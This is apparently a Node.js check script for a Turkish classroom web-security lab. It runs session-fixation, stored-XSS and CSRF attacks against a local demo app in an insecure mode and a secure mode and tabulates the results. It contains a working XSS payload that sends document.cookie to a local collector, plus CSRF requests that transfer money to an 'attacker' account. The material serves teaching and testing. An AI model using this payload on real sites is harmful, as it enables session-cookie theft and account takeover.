// Otomatik kontrol: uygulamayı iki modda başlatır, aynı saldırıları dener ve sonucu tablo olarak basar.
// Çalıştırma:  npm run kontrol
// Ders öncesi "her şey çalışıyor mu?" kontrolü ve canlı demo aksarsa B planı olarak kullanılır.

const { spawn } = require('child_process');
const path = require('path');
const y = require('../ortak/yazdir');

const PORT = 3100;
const TABAN = `http://localhost:${PORT}`;
const XSS = `<img src=x onerror="new Image().src='http://127.0.0.1:4000/topla?c='+encodeURIComponent(document.cookie)">`;

// Çok basit cookie kavanozu (Node'un fetch'i cookie saklamaz)
function kavanoz() {
  const c = {};
  return {
    al(res) {
      for (const sc of res.headers.getSetCookie ? res.headers.getSetCookie() : []) {
        const [ciftt] = sc.split(';');
        const i = ciftt.indexOf('=');
        c[ciftt.slice(0, i)] = { deger: ciftt.slice(i + 1), ham: sc };
      }
    },
    baslik() { return Object.entries(c).map(([k, v]) => `${k}=${v.deger}`).join('; '); },
    sid() { const v = c.sid || c['__Host-sid']; return v ? decodeURIComponent(v.deger).slice(2, 10) : null; },
    ham() { const v = c.sid || c['__Host-sid']; return v ? v.ham : ''; },
  };
}

async function istek(jar, yol, secenek = {}) {
  const res = await fetch(TABAN + yol, { redirect: 'manual', ...secenek, headers: { cookie: jar.baslik(), ...(secenek.headers || {}) } });
  jar.al(res);
  return { durum: res.status, govde: await res.text(), konum: res.headers.get('location') };
}
const form = (o) => ({ method: 'POST', headers: { 'content-type': 'application/x-www-form-urlencoded' }, body: new URLSearchParams(o).toString() });
const token = (html) => (html.match(/name="_csrf" value="([^"]+)"/) || [])[1] || '';
const bakiye = (html) => Number((html.match(/bakiyen: <b>(\d+) TL/) || [])[1]);

function sunucuBaslat(mod) {
  return new Promise((coz, reddet) => {
    const p = spawn(process.execPath, [path.join(__dirname, '..', 'uygulama', 'app.js'), mod], { env: { ...process.env, PORT: String(PORT) } });
    let tamam = false;
    p.stdout.on('data', (d) => { if (!tamam && String(d).includes('Mod:')) { tamam = true; coz(p); } });
    p.stderr.on('data', (d) => process.stderr.write(d));
    p.on('exit', (k) => { if (!tamam) reddet(new Error(`Sunucu başlamadı (çıkış kodu ${k}). npm install yapıldı mı? ${PORT} portu boş mu?`)); });
  });
}

async function senaryo(mod) {
  const sunucu = await sunucuBaslat(mod);
  const sonuc = {};
  try {
    const jar = kavanoz();
    // Giriş ve oturum sabitleme
    let r = await istek(jar, '/login');
    const oncekiId = jar.sid();
    r = await istek(jar, '/login', form({ kullanici: 'ogrenci01', parola: 'Konya42!', _csrf: token(r.govde) }));
    const sonrakiId = jar.sid();
    sonuc.httponly = /HttpOnly/i.test(jar.ham());
    sonuc.samesite = (jar.ham().match(/SameSite=(\w+)/i) || [])[1] || 'yok';
    sonuc.sabitleme = oncekiId && oncekiId === sonrakiId;

    // XSS
    r = await istek(jar, '/');
    await istek(jar, '/defter', form({ metin: XSS, _csrf: token(r.govde) }));
    r = await istek(jar, '/');
    sonuc.xss = r.govde.includes('<img src=x onerror=');
    const b0 = bakiye(r.govde);

    // CSRF: Node'un fetch'i SameSite uygulamaz; cookie'yi gönderen (eski/korumasız) bir tarayıcı gibi davranır
    const get = await istek(jar, '/aktar?alici=saldirgan&miktar=50');
    const post = await istek(jar, '/aktar', form({ alici: 'saldirgan', miktar: '100' }));
    r = await istek(jar, '/');
    const b1 = bakiye(r.govde);
    sonuc.csrfGet = get.durum;
    sonuc.csrfPost = post.durum;
    sonuc.kayip = b0 - b1;
  } finally {
    sunucu.kill();
  }
  return sonuc;
}

(async () => {
  y.baslik('K', 'Otomatik kontrol: güvensiz ve güvenli mod');
  let gs, gv;
  try {
    console.log('  Güvensiz mod test ediliyor…');
    gs = await senaryo('guvensiz');
    console.log('  Güvenli mod test ediliyor…');
    gv = await senaryo('guvenli');
  } catch (e) {
    y.basarisiz(e.message);
    process.exit(1);
  }
  const k = (v) => (v ? y.renk.kirmizi('AÇIK  ') : y.renk.yesil('KAPALI'));
  const satirlar = [
    ['Cookie JavaScript ile okunabilir mi?', !gs.httponly, !gv.httponly, `HttpOnly ${gv.httponly ? '✓' : '✗'}`],
    ['Girişte ID aynı kalıyor mu? (sabitleme)', gs.sabitleme, gv.sabitleme, 'session.regenerate()'],
    ['Ziyaretçi defterinde XSS çalışır mı?', gs.xss, gv.xss, 'kaçışlama + CSP'],
    ['CSRF – GET ile aktarım', gs.csrfGet === 302, gv.csrfGet === 302, `güvenli: HTTP ${gv.csrfGet}`],
    ['CSRF – token\'sız POST ile aktarım', gs.csrfPost === 302, gv.csrfPost === 302, `güvenli: HTTP ${gv.csrfPost}`],
  ];
  console.log('\n  ' + y.renk.kalin('Açık'.padEnd(44) + 'Güvensiz  Güvenli   Savunma'));
  console.log('  ' + '─'.repeat(84));
  for (const [ad, a, b, s] of satirlar) console.log('  ' + ad.padEnd(44) + k(a) + '    ' + k(b) + '    ' + y.renk.soluk(s));
  console.log('\n  Saldırgana giden para:  güvensiz ' + y.renk.kirmizi(gs.kayip + ' TL') + '  ·  güvenli ' + y.renk.yesil(gv.kayip + ' TL'));
  console.log('  Cookie SameSite değeri:  güvensiz ' + gs.samesite + '  ·  güvenli ' + gv.samesite);
  y.gozlem('Bu test cookie\'yi her istekte gönderir (SameSite\'ı bilmeyen eski bir tarayıcı gibi). Güvenli modda CSRF yine de durdu: CSRF token ve "GET durum değiştirmez" kuralı ikinci savunma hattıdır.');

  const beklenen = !gs.httponly && gs.sabitleme && gs.xss && gs.kayip === 150 && gv.httponly && !gv.sabitleme && !gv.xss && gv.kayip === 0;
  console.log('\n  ' + (beklenen ? y.renk.yesil(y.renk.kalin('SONUÇ: Deney seti beklendiği gibi çalışıyor. Derse hazırsınız.')) : y.renk.kirmizi(y.renk.kalin('SONUÇ: Beklenmeyen bir sonuç var, yukarıdaki tabloyu inceleyin.'))) + '\n');
  process.exit(beklenen ? 0 : 1);
})();
